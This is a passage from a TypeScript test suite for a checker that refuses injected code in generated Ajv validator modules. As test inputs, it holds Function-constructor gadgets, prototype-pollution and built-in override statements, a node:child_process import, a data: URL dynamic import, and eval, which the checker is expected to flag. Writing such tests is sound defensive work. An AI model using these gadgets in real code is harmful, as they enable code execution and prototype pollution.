      ['Object.setPrototypeOf(data, null);', [NOT_MEMBER('Object.setPrototypeOf')]],
      ['Object.defineProperty(Object.getPrototypeOf({}), "x", {});', [NOT_MEMBER('Object.defineProperty'), NOT_MEMBER('Object.getPrototypeOf')]],
      ['Object.getOwnPropertyDescriptor(Array, "isArray").value(1);', [NOT_MEMBER('Object.getOwnPropertyDescriptor')]],
      ['Object.freeze(Array);', [ARGUMENT('Object.freeze')]],
      ['Object.assign(data, {x: 1});', [ARGUMENT('Object.assign')]],
      ['Object.create(Array);', [ARGUMENT('Object.create')]],
      ['const func9999 = Object;', [NOT_MEMBER('Object')]],
      ['Object.entries(data);', [NOT_MEMBER('Object.entries')]],
      ['Object["defineProperty"](Array, "isArray", {});', [NOT_MEMBER('Object'), NOT_MEMBER('Array')]],
      ['Object?.keys(data);', [NOT_MEMBER('Object')]],
      ['Array.of(1);', [NOT_MEMBER('Array.of')]],
      ['Array.isArray.call = isNaN;', [NOT_MEMBER('Array.isArray.call')]],
      ['const r = RegExp("a");', ['RegExp used other than as new RegExp(...)']],
      ['const r = RegExp;', ['RegExp used other than as new RegExp(...)']],
      ['x.Object.defineProperty(1);', []]
    ];
    for (const [code, found] of cases) {
      const problems = emittedProblems(code, want);
      for (const f of found) expect(problems.some((p) => p.startsWith(f)), `${code} -> ${f}: ${JSON.stringify(problems)}`).toBe(true);
    }
    // the shapes Ajv writes pass
    for (const fine of [
      'for(let i0=0; i0<len0; i0++){ x = 1; }',
      'for(const key0 of Object.keys(data)){ if (key0 === 1) {} }',
      'for(const key1 of Object.keys(data1)){ if (key1 == 2) {} }',
      'const props1 = Object.assign(props0, props2); const f = Object.freeze(Object.assign(Object.create(null), {a: 1}));',
      'const pattern9 = new RegExp("^a$", "u"); const ok = Array.isArray(data) && Object.keys(data).length === 1;',
      'if (data1[i0] === 1 || data.a >= 2 || data.b == 3) {}',
      'const func9 = Object.prototype.hasOwnProperty; const q = func9.call(data, "k");'
    ]) {
      expect(emittedProblems(fine, want).filter((p) => /a \] or \}|for loop|built-in member|an argument Ajv|RegExp used/.test(p)), fine).toEqual([]);
    }
    // a member that the list names but no pin covers is refused too, not waved through
    expect(emittedProblems('Object.entries(data);', want, [...identifierList.members, 'Object.entries'])).toContain(ARGUMENT('Object.entries'));
    // the members come from the list: with one removed, its use is refused
    expect(emittedProblems('Object.keys(data);', want, identifierList.members.filter((m) => m !== 'Object.keys'))).toContain(NOT_MEMBER('Object.keys'));
  });

  it('does not let a variable be pointed at a built-in through the roots Ajv assigns: props, evaluated, validate.evaluated and func are pinned', () => {
    const want = new Set<string>();
    const ALIAS = 'of a form Ajv does not write';
    const USED = 'used other than as its declaration or as a call';
    const ARG = 'Object.assign( with an argument Ajv does not write';
    const cases: [string, string[]][] = [
      ['const props9 = func0; Object.assign(props9, {call: () => false});', [ALIAS, USED, ARG]],
      ['validate9001.evaluated = {props: func0};', [ALIAS, USED]],
      ['validate9001.evaluated = {"props": func0};', [ALIAS]],
      ['props9 = func0;', [ALIAS, USED]],
      ['props9 += func0;', [ALIAS]],
      ['props9 ||= func0;', [ALIAS]],
      ['let props9; props9 = Object;', [ALIAS, 'Object is not a built-in member']],
      ['const evaluated9 = func0;', [ALIAS, USED]],
      ['evaluated0.props = func0;', [ALIAS, USED]],
      ['evaluated0.items = props0;', [ALIAS]],
      ['validate9.evaluated.props = func0;', ['an assignment to a member of validate9', USED]],
      ['validate9.errors.length = 0;', ['an assignment to a member of validate9']],
      ['const x = func0;', [USED]],
      ['const x = Object.prototype.hasOwnProperty;', ['Object.prototype.hasOwnProperty read other than in']],
      ['const a = Object.assign; a(Array, {});', [ARG]],
      ['const k = Object.keys;', ['Object.keys( with an argument Ajv does not write']],
      ['Object.assign(props9, data);', [ARG]],
      ['Object.assign(Object.create(null), data);', [ARG]]
    ];
    for (const [code, found] of cases) {
      const problems = emittedProblems(code, want);
      for (const f of found) expect(problems.some((p) => p.includes(f)), `${code} -> ${f}: ${JSON.stringify(problems)}`).toBe(true);
    }
    for (const fine of [
      'let props0 = true; const props1 = validate63.evaluated.props; props2 = props2 || {}; props3 = true;',
      'const evaluated0 = validate63.evaluated; evaluated0.props = undefined; evaluated0.props = props0; evaluated0.items = undefined;',
      'validate63.evaluated = {"dynamicProps":false,"dynamicItems":false}; validate64.evaluated = {"props":true,"dynamicProps":false,"dynamicItems":false};',
      'const func9 = Object.prototype.hasOwnProperty; if (func9.call(data, key0)) {} const n = func10(data);',
      'Object.assign(props0, props1); Object.assign(props0, props1);'
    ]) {
      expect(emittedProblems(fine, want).filter((p) => p.includes(ALIAS) || p.includes(USED) || p.includes('an argument Ajv') || p.includes('read other than')), fine).toEqual([]);
    }
  });

  it('refuses shadowing through a later declarator, a pattern in any position, an arrow function and a method shorthand', () => {
    const derived = new Set<string>();
    const NOT_LISTED = (names: string): string => `an identifier that is not on the list (generated-identifiers.json): ${names}`;
    const decl = (name: string): string => `a declaration of ${name}, which is neither a generated local nor a declared export`;
    const loopVar = (name: string): string => `a declaration of ${name}: a loop variable or a function name is not declared as a variable`;
    const pattern = 'a const, let or var that does not declare a plain name (a destructuring pattern)';
    expect(identifierProblems('const vErrors = null, Object = 1;', derived)).toEqual([decl('Object')]);
    expect(identifierProblems('let i0 = 0, Object = 1, Array = 2, RegExp = 3, isFinite = 4, isNaN = 5;', derived)).toEqual([
      loopVar('i0'), decl('Object'), decl('Array'), decl('RegExp'), decl('isFinite'), decl('isNaN')
    ]);
    expect(identifierProblems('const err0 = 0, {Object: data0} = {};', derived)).toEqual([pattern]);
    expect(identifierProblems('const err0 = 0, [Array] = [1];', derived)).toEqual([pattern]);
    expect(identifierProblems('let err0, err1 = 1, , err2;', derived)).toEqual([pattern]);
    // commas inside brackets do not split a declarator, every declarator is a plain local or declared name, and the end of a statement is found
    expect(identifierProblems('const err0 = f(a, b), err1 = [1, 2], err2 = {x: 1, y: 2};', derived)).toEqual([NOT_LISTED('a, b, f')]);
    expect(identifierProblems('const err0 = data, err1 = data', derived)).toEqual([]);
    expect(identifierProblems('if (x) { const err0 = data } const err1 = data;', derived)).toEqual([NOT_LISTED('x')]);
    expect(identifierProblems('const err0 = (1), err9 = data', derived)).toEqual([]);
    // the heads of for are pinned by their own rule and are not declarators; a loop variable or a function name is never declared outside a head
    expect(identifierProblems('for(const key0 of Object.keys(data)){ const err1 = data; }', derived)).toEqual([]);
    expect(identifierProblems('const key9 = data;', derived)).toEqual([loopVar('key9')]);
    expect(identifierProblems('let validate9 = data;', derived)).toEqual([loopVar('validate9')]);
    const want = new Set<string>();
    const has = (code: string, ...found: string[]): void => {
      const problems = emittedProblems(code, want);
      for (const f of found) expect(problems.some((p) => p.startsWith(f)), `${code} -> ${f}: ${JSON.stringify(problems)}`).toBe(true);
    };
    const ARROW = 'an arrow function (=>)';
    const METHOD = 'a method shorthand or a call right after { or ,';
    has('const err0 = (Object, Array, RegExp) => 0;', ARROW, 'Object is not a built-in member');
    has('const err0 = { data0(Object) { return Object; } };', METHOD);
    has('const err0 = data => 0;', ARROW);
    has('x = {a: 1, b(c) { return c; }};', METHOD);
    has('x = f({a: 1}, g(2));', METHOD);
    // what Ajv writes passes: a block that opens with if or for, an object of keys, and comparisons
    expect(emittedProblems('let x, y, z; if (a) { if (b) { x = 1; } for(let i0=0; i0<len0; i0++){ y = 2; } } z = {instancePath, schemaPath: 1, params: {limit: 1}};', want)).toEqual([]);
  });

  it('refuses an optional call and a new before anything but RegExp, and allows a property that is only called new', () => {
    const want = new Set<string>();
    const OPTIONAL = 'an optional call (?.( )';
    const NEW = 'new before anything other than RegExp';
    const found = (code: string): string[] => emittedProblems(code, want);
    for (const code of ['validate63?.(schema28);', 'x = validate63 ?. (schema28);', 'x = data?.\n(1);', 'x = (isNaN)?.(1);']) {
      expect(found(code).some((p) => p.startsWith(OPTIONAL)), code).toBe(true);
    }
    for (const code of ['new validate63(schema28);', 'x = new validate63(schema28);', 'x = new\nvalidate63(1);', 'x = new (Array)(3);', 'x = new RegExpX("a", "u");', 'x = new.target;', 'x = new Object();', 'x = new Function("return 1");']) {
      expect(found(code).some((p) => p.startsWith(NEW)), code).toBe(true);
    }
    // not these: a property named new is only a property, `?.` without a call is refused elsewhere, and new RegExp( is the one construction Ajv writes
    for (const code of ['x = data.new;', 'x = data1.new !== undefined;', 'x = renew(1);', 'x = new_value;', 'x = $new;', 'x = new RegExp("^a$", "u");']) {
      expect(found(code).filter((p) => p.startsWith(NEW) || p.startsWith(OPTIONAL)), code).toEqual([]);
    }
  });

  /**
   * How much more work one text of 100,000 characters is than eight texts of an eighth of that: about 1 when the work grows with the length,
   * and about 8 when it grows with the square of it. It counts the processor time of this thread, so waiting on a busy computer does not
   * count. It repeats both until the pieces take 5 ms, because the clock and a single pause of the engine would decide a shorter reading.
   * A high reading is measured again, up to three times.
   */
  function growth(text: (length: number) => string): number {
    const want = new Set<string>();
    const long = 100_000;
    const [whole, piece] = [text(long), text(long / 8)];
    const work = (code: string, times: number): number => {
      const before = process.threadCpuUsage();
      for (let n = 0; n < times; n++) emittedProblems(code, want);
      const { user, system } = process.threadCpuUsage(before);
      return user + system;
    };
    expect(Array.isArray(emittedProblems(piece, want)), text(60)).toBe(true); // This first call costs more, so it is not measured.
    let least = Infinity;
    for (let n = 0; n < 3 && !(least < 2); n++) {
      let times = 1;
      let pieces = work(piece, 8);
      while (pieces < 5000 && times < 32) {
        times *= 2;
        pieces = work(piece, 8 * times);
      }
      if (pieces > 0) least = Math.min(least, work(whole, times) / pieces);
    }
    return least;
  }

  it('decides the pinned assignment and call patterns of a long adversarial input in work that grows with its length', () => {
    const inputs: ((long: number) => string)[] = [
      (long) => `validate9${' '.repeat(long)}= Object.keys;`, // a pinned target, a long gap, a form Ajv does not write: the message names the target without scanning back over the gap
      (long) => `validate9${' '.repeat(long)}+= 1;`,
      (long) => `${'validate9 '.repeat(long / 10)}= 1;`,
      (long) => `${'len0 '.repeat(long / 5)}`,
      (long) => `func0${' '.repeat(long)}.call(data, 0 );`,
      (long) => `func0.call(${'a'.repeat(long)}, 0 );`,
      (long) => `${'func0.call(data, 0 ) '.repeat(long / 20)}`,
      (long) => `${'func0 '.repeat(long / 6)}`,
      (long) => ' '.repeat(long),
      (long) => `x = ${'.'.repeat(long)}`,
      (long) => `x = ${'?.('.repeat(long / 3)}`,
      (long) => `x = ${'new '.repeat(long / 4)}`
    ];
    for (const input of inputs) expect(growth(input), input(60)).toBeLessThan(2);
    // and the message for a gap still names the target, not the gap
    const named = emittedProblems(`validate9${' '.repeat(40)}= Object.keys;`, new Set()).find((p) => p.startsWith('an assignment to validate9 of a form'));
    expect(named).toBeDefined();
  }, 60_000);

  it('walks back over the brackets of a long text once, not once per bracket', () => {
    // tens of thousands of brackets, each with a name or a chain before it: a walk back over the whole text from each grows with the square of the length
    const inputs: ((long: number) => string)[] = [
      (long) => `func0.call(${'[]'.repeat(long / 2)}, 0 );`,
      (long) => `x = data${'[0]'.repeat(long / 3)}`,
      (long) => `${'f(schema1.oneOf[0].a.oneOf[1]) '.repeat(long / 30)}`,
      (long) => `${'x[0]\n'.repeat(long / 5)}`,
      (long) => `${'schema1.oneOf [0].a.oneOf[1];\n'.repeat(long / 30)}`
    ];
    for (const input of inputs) expect(growth(input), input(60)).toBeLessThan(2);
  }, 60_000);

  it('requires the one import of the length function exactly when a module calls it, under the name it calls', () => {
    const line = 'import func63 from "../ucs2length";';
    const header = '// a\n// b\n// @ts-nocheck\n';
    const call = 'function validate99(data){\n  return func63(data) > 1;\n}\n';
    const text = (imports: string[], body: string): string => `${header}${imports.map((i) => `${i}\n`).join('')}"use strict";\n${body}`;
    expect(importProblems(text([line], call))).toEqual([]);
    expect(importProblems(text([], 'function validate99(data){\n  return data;\n}\n'))).toEqual([]);
    expect(importProblems(text([], 'const msg = "func63(x) is only text";\nconst func0 = Object.prototype.hasOwnProperty;\nx = func0.call(data, "a");\n'))).toEqual([]);
    const refused = (name: string, imports: string[], body: string): void => {
      expect(importProblems(text(imports, body)), name).toEqual([expect.stringContaining('want exactly one import funcN from "../ucs2length"')]);
    };
    refused('the import deleted while the module calls it', [], call);
    refused('an import with no call', [line], 'x = 1;\n');
    refused('another name than the one called', [line.replace('func63', 'func5')], call);
    refused('a second import of the same form', [line, line], call);
    refused('a second import of another module', [line, 'import evil from "node:child_process";'], call);
    refused('another path', [line.replace('"../ucs2length"', '"./ucs2length"')], call);
    refused('a package', [line.replace('"../ucs2length"', '"ajv/dist/runtime/ucs2length"')], call);
    refused('an indented import', [`  ${line}`], call);
    refused('two names called', [line], call + call.replace(/func63/g, 'func64').replace('validate99', 'validate98'));
  });

  it('refuses a computed key that can be built at run time, and pins bracket access to the two forms Ajv writes', () => {
    const want = new Set<string>();
    const BRACKET = 'a bracket access that is not one Ajv writes';
    const LOOPVAR = 'a loop variable (keyN, iN) written outside its for head';
    const has = (code: string, ...found: string[]): void => {
      const problems = emittedProblems(code, want);
      for (const f of found) expect(problems.some((p) => p.startsWith(f)), `${code} -> ${f}: ${JSON.stringify(problems)}`).toBe(true);
    };
    for (const code of [
      'x = data[k];', 'x = data["constr"+"uctor"];', 'x = data[`constructor`];', 'x = data[key0];', 'x = data[i0 + 1];', 'x = data[0];', 'x = (data)[i0];', 'x = data.a[i0];',
      'x = data[i0][i0];', 'x = data[ "a" ];', 'x = data1[key1];', 'x = schema12.oneOf[i0];', 'x = schema12.oneOf["a"];', 'x = schema12.properties[0];', 'x = f()[0];', 'x = y[0];',
      'const k = "constr" + "uctor"; x = data[k][k]("return 1")();', 'data[i0 = "constructor"];'
    ]) has(code, BRACKET);
    has('const key9 = "constr" + "uctor"; x = data[key9][key9]("return 1")();', BRACKET);
    // padding between the name and the bracket does not hide the name, and `?.[` is an access too
    has(`isNaN${' '.repeat(250)}["constr"+"uctor"];`, BRACKET);
    has(`isNaN${'\n'.repeat(250)}["constr"+"uctor"];`, BRACKET);
    has(`data${' '.repeat(600)}[k];`, BRACKET);
    has('isNaN?.["constr"+"uctor"];', BRACKET);
    has('x = data?.[i0];', BRACKET);
    has('x = data1?. [ i0 ];', BRACKET);
    has('x = (isNaN)?.["constr"+"uctor"];', BRACKET);
    // a branch of a oneOf below the root is read at schemaN, then property names, then .oneOf (nested arrays of oneOf leaves with a pattern and a length limit)
    const accessProblems = (code: string): string[] => emittedProblems(code, want).filter((p) => p.startsWith(BRACKET));
    for (const code of ['x = schema12.oneOf[0];', 'x = schema12.properties.rows.items.oneOf[3];', 'x = schema1.properties.a.items.items.items.oneOf[12];', `x = schema5.properties.${'a'.repeat(48)}.oneOf[0];`,
      // a oneOf nested in a oneOf branch, at any depth
      'x = schema12.properties.nested_obj.properties.pick.oneOf[1].properties.sub.oneOf[0];', 'x = schema12.oneOf[0].oneOf[1].oneOf[2].oneOf[3];',
      'x = schema12.properties.a.oneOf[10].properties.b.oneOf[11].properties.c.oneOf[12];',
      'x = schema12.oneOf[1].properties.sub.oneOf[1].properties.deep.oneOf[0].properties;'
    ]) {
      expect(accessProblems(code), code).toEqual([]);
    }
    for (const code of [
      'x = schema12.properties.rows.items.oneOf[i0];', 'x = schema12.properties.rows.items.oneOf[0 + 0];', 'x = schema12.properties.rows.items[0];', 'x = schema12.properties["rows"].oneOf[0];',
      'x = schema12.Properties.oneOf[0];', 'x = a.schema12.oneOf[0];', 'x = f().schema12.oneOf[0];', 'x = schema12.properties..oneOf[0];', 'x = schema12.properties.1a.oneOf[0];',
      `x = schema12.properties.${'a'.repeat(49)}.oneOf[0];`, 'x = schema12.properties.rows.oneOf[0][0];', 'x = schema12.properties.rows.anyOf[0];', 'x = xschema12.oneOf[0];',
      // nested oneOf: only a branch number directly after .oneOf joins the chain, and the last bracket is always the pinned one
      'x = schema12.oneOf["x"];', 'x = schema12.oneOf[k];', 'x = schema12.oneOf[0+1];', 'x = schema12.oneOf[ 0 ];', 'x = schema12.oneOf[0]["constructor"];', 'x = schema12.oneOf[0][k];',
      'x = schema12.oneOf[0].properties.a.oneOf[k];', 'x = schema12.oneOf[0].properties.a.oneOf["x"];', 'x = schema12.oneOf[0].properties.a.oneOf[0+1];',
      'x = schema12.oneOf[0].properties.a.oneOf[0]["constructor"];', 'x = schema12.properties[0].oneOf[1];', 'x = schema12.items[1].oneOf[0];', 'x = schema12.properties.a[0].oneOf[0];',
      'x = schema12.oneOf[0][1].oneOf[0];', 'x = f().oneOf[0].properties.a.oneOf[0];', 'x = a.schema12.oneOf[0].properties.b.oneOf[0];', 'x = schema12.oneOf[x].properties.a.oneOf[0];',
      'x = schema12.oneOf[0].Properties.a.oneOf[0];', 'x = schema12.oneOf[0]..a.oneOf[0];',
      // the chain is whole: a gap before a bracket in it breaks it, and a bracket after a non-oneOf name never joins it
      'x = schema12.oneOf [0];', 'x = schema12.oneOf [0].properties.a.oneOf[0];', 'x = schema12.oneOf\n[0].properties.a.oneOf[0];', 'x = schema12.properties.a[0].oneOf[0].b.oneOf[1];', 'x = data[0]data[i0];'
    ]) {
      expect(accessProblems(code), code).not.toEqual([]);
    }
    has('x = schema12.properties.constructor.oneOf[0];', 'the text constructor');
    expect(identifierProblems('const key9 = "constr" + "uctor";', new Set())).toContain('a declaration of key9: a loop variable or a function name is not declared as a variable');
    // the loop variables are only ever the loop key and the counter
    has('for(const key0 of ["constructor"]){ x = 1; }', 'a for loop whose head is not one Ajv writes');
    has('for(const key0 of Object.keys(data), ["constructor"]){ x = 1; }', 'a for loop whose head is not one Ajv writes');
    has('for(let i0=0; i0<len0; i0++, i0++){ x = 1; }', 'a for loop whose head is not one Ajv writes');
    has('for(let i0=1; i0<len0; i0++){ x = 1; }', 'a for loop whose head is not one Ajv writes');
    has('for(const key0 in data){ x = 1; }', 'a for loop whose head is not one Ajv writes');
    has('for(const key0 of Object.keys(data)){ key0 = "constructor"; }', LOOPVAR);
    has('for(let i0=0; i0<len0; i0++){ i0 = "constructor"; }', LOOPVAR);
    has('for(let i0=0; i0<len0; i0++){ i0 += "x"; }', LOOPVAR);
    has('for(let i0=0; i0<len0; i0++){ i0++; }', LOOPVAR);
    has('for(let i0=0; i0<len0; i0++){ --i0; }', LOOPVAR);
    has('key3 = "constructor";', LOOPVAR);
    has('len0 = "x";', 'an assignment to len0 of a form Ajv does not write');
    // the two forms, and an array literal, are not accesses
    expect(emittedProblems('const len0 = data1.length; for(let i0=0; i0<len0; i0++){ const err0 = data1[i0]; } x = data[i1]; y = func9.call(schema12.oneOf[0].properties,  0 ); vErrors = [err0]; z = [{instancePath}];', want).filter((p) => p.startsWith(BRACKET))).toEqual([]);
  });

  it('pins the targets Ajv assigns to a built-in-free form, and a function name can only be a function declaration', () => {
    const want = new Set<string>();
    const ALIAS = 'of a form Ajv does not write';
    const has = (code: string, ...found: string[]): void => {
      const problems = emittedProblems(code, want);
      for (const f of found) expect(problems.some((p) => p.includes(f)), `${code} -> ${f}: ${JSON.stringify(problems)}`).toBe(true);
    };
    has('validate9 = Object.keys;', ALIAS);
    has('validate9 = func0;', ALIAS);
    has('validate9 += 1;', ALIAS);
    expect(identifierProblems('const validate9 = data;', new Set())).toContain('a declaration of validate9: a loop variable or a function name is not declared as a variable');
    has('const validate9 = data;', ALIAS);
    has('validate9.errors = Object;', ALIAS);
    has('validate9.errors = func0;', ALIAS);
    has('vErrors = Object;', ALIAS, 'Object is not a built-in member');
    has('vErrors = func0;', ALIAS);
    has('errors = Object;', ALIAS);
    has('errors = func0;', ALIAS);
    has('data = Object;', ALIAS);
    has('data = func0;', ALIAS);
    has('data9 = Object;', ALIAS);
    has('data9 = func0;', ALIAS);
    has('let data9 = validate1;', ALIAS);
    has('len0 = data.constructor;', ALIAS);
    // the forms Ajv writes
    expect(
      emittedProblems(
        'let vErrors = null; vErrors = [err0]; vErrors = vErrors === null ? validate9.errors : vErrors.concat(validate9.errors); errors = vErrors.length; errors = 0; errors = _errs1;' +
          ' validate9.errors = [{instancePath, schemaPath: 1}]; validate9.errors = vErrors; let data9 = data.kind; data9 = data8.items; const len0 = data9.length;',
        want
      ).filter((p) => p.includes(ALIAS))
    ).toEqual([]);
  });

  it('compares the pinned right-hand sides as the whole statement, not by prefix: nothing may follow the value but the semicolon', () => {
    const want = new Set<string>();
    const ALIAS = 'of a form Ajv does not write';
    const refused = (code: string): void => {
      const problems = emittedProblems(code, want);
      expect(problems.some((p) => p.includes(ALIAS) || p.includes('a for loop whose head') || p.includes('with an argument Ajv does not write') || p.includes('used other than')), `${code}: ${JSON.stringify(problems)}`).toBe(true);
    };
    for (const code of [
      'props9 = true || Object.assign(Array, {isArray: isNaN});',
      'props9 = validate1.evaluated.props, Object.defineProperty(Array, "isArray", {});',
      'props9 = true\nObject.defineProperty(Array, "isArray", {})',
      'props9 = (true);',
      'props9 = true, props8 = func0;',
      'props9 = true ? func0 : 1;',
      'let data9 = data8[i0], func0;',
      'let data9 = data8[i0] || func0;',
      'let data9 = data8[key0];',
      'let data9 = data8[i0].x;',
      'data9 = data8[0];',
      'props9 = props8 || {} || func0;',
      'props9 = validate1.evaluated.props.x;',
      'evaluated0.props = undefined || func0;',
      'evaluated0.props = props0, func0;',
      'evaluated0.items = undefined, Object.defineProperty(Array, "x", {});',
      'const evaluated0 = validate1.evaluated, func0;',
      'validate9.evaluated = {"props":true,"items":false}, Object.freeze(Array);',
      'validate9.evaluated = {"props":true,"dynamicProps":false,"dynamicItems":false} || func0;',
      'vErrors = null, Object.freeze(Array);',
      'vErrors = [err0].concat(func0);',
      'errors = 0 + func0;',
      'validate9.errors = vErrors, Object.freeze(Array);',
      'len0 = data1.length || func0;',
      'let data9 = data.kind || func0;',
      'for(const key0 of Object.keys(data), ["constructor"]){}',
      'x = Object.keys(data, y);',
      'x = Object.keys(data).concat(func0);',
      'x = Array.isArray(data, y);',
      'x = func9.call(data, key0, y);',
      'x = func9.call(data, 0 , y);',
      'x = func63(data, y);',
      'x = func63(data) + func9;',
      'const func9 = Object.prototype.hasOwnProperty, func8 = Object;',
      'x = Object.assign(props0, props1, Array);',
      'x = Object.create(null, y);'
    ]) refused(code);
    // and the same statements, cut to the forms Ajv writes, pass
    for (const code of [
      'let data9 = data8[i0];', 'data9 = data[i1];', 'let data9 = data.kind;', 'data9 = data8.items;',
      'props9 = true;', 'props9 = validate1.evaluated.props;', 'props9 = props8 || {};', 'evaluated0.props = undefined;', 'evaluated0.props = props0;', 'evaluated0.items = undefined;',
      'validate9.evaluated = {"props":true,"dynamicProps":false,"dynamicItems":false};', 'vErrors = null;', 'vErrors = [err0];', 'errors = vErrors.length;', 'len0 = data1.length;',
      'for(const key0 of Object.keys(data1)){}', 'x = Object.keys(data);', 'x = Array.isArray(data1);', 'x = func9.call(data1, key0);', 'x = func63(data);', 'x = func9.call(schema12.properties.kind_body.properties, "a");'
    ]) {
      expect(emittedProblems(code, want).filter((p) => p.includes(ALIAS) || p.includes('a for loop whose head') || p.includes('with an argument Ajv does not write') || p.includes('used other than')), code).toEqual([]);
    }
  });

  it('matches a banned word as a whole token: a property such as prototype_id passes, .prototype and .constructor are refused', () => {
    const want = new Set<string>();
    const texts = (code: string): string[] => emittedProblems(code, want).filter((p) => p.startsWith('the text '));
    expect(texts('data.prototype_id; data.prototypes; data.constructor_name; data.my_prototype; data.constructors; data.__proto__x;')).toEqual([]);
    expect(texts('const data9 = data.prototype_id;')).toEqual([]);
    expect(texts('data.prototype;')).toEqual([word('prototype')]);
    expect(texts('data.constructor;')).toEqual([CONSTRUCTOR_TEXT]);
    expect(texts('data.prototype_id; data.prototype;')).toEqual([word('prototype')]);
    expect(texts('data.constructor_name; x = data.constructor ;')).toEqual([CONSTRUCTOR_TEXT]);
    expect(texts('data.__proto__;')).toEqual([word('__proto__')]);
    expect(texts('data .prototype;')).toEqual([word('prototype')]);
    expect(texts('(data).constructor;')).toEqual([CONSTRUCTOR_TEXT]);
  });

  it('generates validators for a schema whose properties are called prototype_id, prototypes and constructor_name', async () => {
    const d = contractDir({
      defs: {
        queries: {
          req_one: {
            type: 'object',
            properties: { kind: { const: 'request' }, prototype_id: { type: 'string' }, prototypes: { type: 'integer', minimum: 0, maximum: 9 }, constructor_name: { type: 'string' } },
            required: ['kind', 'prototype_id'],
            additionalProperties: false
          }
        }
      }
    });
    const code = renderValidatorGroup(loadContract(d), 'requests');
    expect(code).toContain('data.prototype_id');
    expect(code).toContain('data.constructor_name');
    const { requests } = await modules(d);
    const v = requests.requestValidators['q.one'];
    expect(v({ kind: 'request', prototype_id: 'a' })).toBe(true);
    expect(v({ kind: 'request', prototype_id: 'a', prototypes: 3, constructor_name: 'c' })).toBe(true);
    expect(v({ kind: 'request' })).toBe(false);
    expect(v({ kind: 'request', prototype_id: 'a', prototypes: 99 })).toBe(false);
    expect(v({ kind: 'request', prototype_id: 'a', prototype: 1 })).toBe(false);
  });

  it('refuses a way to the function constructor or a prototype that needs no string trick, and an assignment to a built-in', () => {
    const want = new Set<string>();
    const member = (root: string): string => `an assignment to a member of ${root}`;
    const has = (code: string, ...found: string[]): void => {
      const problems = emittedProblems(code, want);
      for (const f of found) expect(problems.some((p) => p.startsWith(f)), `${code} -> ${f}: ${JSON.stringify(problems)}`).toBe(true);
    };
    has('Object.constructor?.("return 1")();', word('constructor'));
    has('const func9999 = Object.constructor;\nfunc9999("return 1")();', word('constructor'));
    has('Object.constructor.call(null, "return 1")();', word('constructor'));
    has('Object.constructor.bind(null, "return 1")()();', word('constructor'));
    has('Object.getPrototypeOf(validate63).constructor;', word('constructor'));
    has('Object.prototype.polluted = true;', word('prototype'), member('Object'));
    has('Object.hasOwn = isNaN;', member('Object'));
    has('Object.__proto__;', word('__proto__'));
    for (const hook of ['__defineGetter__', '__defineSetter__', '__lookupGetter__', '__lookupSetter__']) has(`data.${hook}("x", f);`, word(hook));
    has('Array.prototype.push = isNaN;', word('prototype'), member('Array'));
    has('RegExp.prototype.test = isNaN;', word('prototype'), member('RegExp'));
    has('Array.isArray = isNaN;', member('Array'));
    has('Object["hasOwn"] = isNaN;', member('Object'));
    for (const op of ['+=', '-=', '*=', '/=', '%=', '&=', '|=', '^=', '**=', '<<=', '>>=', '>>>=', '&&=', '||=', '??=']) has(`Object.hasOwn ${op} 1;`, member('Object'));
    has('const func9 = Object.prototype.hasOwnProperty;\nfunc9.call = isNaN;', member('func9'));
    has('Object.prototype.hasOwnProperty = isNaN;', word('prototype'), member('Object'));
    has('Object.prototype.hasOwnProperty.call = isNaN;', member('Object'));
    has('data.x = 1;', member('data'));
    has('data5.y = 1;', member('data5'));
    has('Object.hasOwn++;', 'an increment or decrement of a member');
    has('--Object.hasOwn;', 'an increment or decrement of a member');
    has('data1[i0]--;', 'an increment or decrement of a member');
    // the words inside string literals are data, and the one read Ajv writes is allowed
    expect(emittedProblems('let x, y; const func9 = Object.prototype.hasOwnProperty; x = func9.call(data, "constructor"); y = "prototype __proto__";', want)).toEqual([]);
    // what Ajv does write: members of validate, evaluated and vErrors, and comparisons and arrows around members
    expect(
      emittedProblems(
        'let errors, g; validate63.errors = [{instancePath}]; validate63.evaluated = {"props":true,"dynamicProps":false,"dynamicItems":false}; const evaluated0 = validate63.evaluated;' +
          ' evaluated0.props = undefined; evaluated0.items = undefined; evaluated0.props = props3; vErrors.length = errors;' +
          ' if (data.a == 1 && data.b === 2 && data.c !== 3 && data.d <= 4 && data.e >= 5) { errors++; } g = data.m ? data.n : data.o;',
        want
      )
    ).toEqual([]);
  });

  it('checks the emitted module: require, import(, eval, Function, a constructor gadget, a timer, the flag string, the pattern set', () => {
    const want = new Set(['^a$']);
    const site = 'let x; const p = new RegExp("^a$", "u");';
    expect(emittedProblems(site, want)).toEqual([]);
    expect(emittedProblems(`${site} x = require("y");`, want)).toEqual(['a require( remains in the generated validators']);
    expect(emittedProblems(`${site} eval("1");`, want)).toEqual(['eval( or Function( in the generated validators (the CSP forbids it)']);
    expect(emittedProblems(`${site} new Function("1");`, want)).toEqual(['eval( or Function( in the generated validators (the CSP forbids it)', expect.stringContaining('new before anything other than RegExp')]);
    expect(emittedProblems(`${site} import("data:text/javascript,1");`, want)).toEqual(['an import( call in the generated validators', IMPORT_WORD]);
    expect(emittedProblems(`${site} import ("x");`, want)).toEqual(['an import( call in the generated validators', IMPORT_WORD]);
    expect(emittedProblems(`${site} setTimeout("x", 1);`, want)).toEqual(['a timer call in the generated validators']);
    expect(emittedProblems(`${site} setInterval(f, 1);`, want)).toEqual(['a timer call in the generated validators']);
    // the gadget rule reads the raw text, where a string literal still shows; the text rule reads outside string literals
    for (const gadget of ['x["constructor"]["constructor"]', '(()=>1)["constructor"]("return 1")()']) {
      expect(emittedProblems(`${site} ${gadget};`, want), gadget).toEqual(expect.arrayContaining([GADGET])); // the bracket accesses and the arrow are refused as well
      expect(emittedProblems(`${site} ${gadget};`, want).filter((p) => p !== GADGET && !p.startsWith('a bracket access') && !p.startsWith('an arrow function') && !p.startsWith('a ( that starts')), gadget).toEqual([]);
    }
    for (const gadget of ['x.constructor.constructor("y")()', 'constructor.constructor', 'constructor("y")', 'x.constructor ("y")']) {
      expect(emittedProblems(`${site} ${gadget};`, want).filter((p) => !p.startsWith('a ( that starts')), gadget).toEqual([GADGET, CONSTRUCTOR_TEXT]); // `)()` is refused too, as a call of a result
    }
    for (const gadget of ["x['constructor'].constructor", "x['constructor' ]('y')", 'x[`constructor`]("y")']) {
      expect(emittedProblems(`${site} ${gadget};`, want), gadget).toEqual(expect.arrayContaining([GADGET, QUOTE_OUTSIDE]));
    }
    for (const bad of ['export * from "data:text/javascript,1";', 'export { a } from "node:child_process";', 'export*from"x";', "import x from 'y';", 'export{a};']) {
      expect(emittedProblems(`${site} ${bad}`, want).length, bad).toBeGreaterThan(0);
    }
